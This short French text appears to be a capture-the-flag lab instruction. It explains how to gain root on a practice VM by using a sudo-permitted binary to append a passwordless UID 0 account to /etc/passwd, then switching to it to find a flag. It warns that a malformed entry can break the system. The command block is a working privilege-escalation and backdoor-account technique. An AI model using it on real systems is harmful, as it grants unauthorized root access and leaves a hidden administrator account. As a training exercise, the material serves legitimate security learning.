Utiliser ce binaire pour ajouter un compte admin sans mot de passe personnel sur le serveur.
Vous allez modifier un fichier système pour vous créer un compte root. C'est mieux de ne pas tout casser.
Une erreur format peut planter le système.
Effacer le fichier rend impossible de se connecter...
Dans ce cas, seule solution, effacer la VM SANS la sauver et la réinstancier.
````
echo "XXMONCOMPTEADMINPERSO::0:0:::/bin/bash" | sudo XXBINAIRESUDO -a /etc/passwd
cat /etc/passwd
su XXMONCOMPTEADMINPERSO
````

Le flag est le titre du fichier flag/.txt qui trouve dans le répertoire home de root au format Wxx xxx!!!!
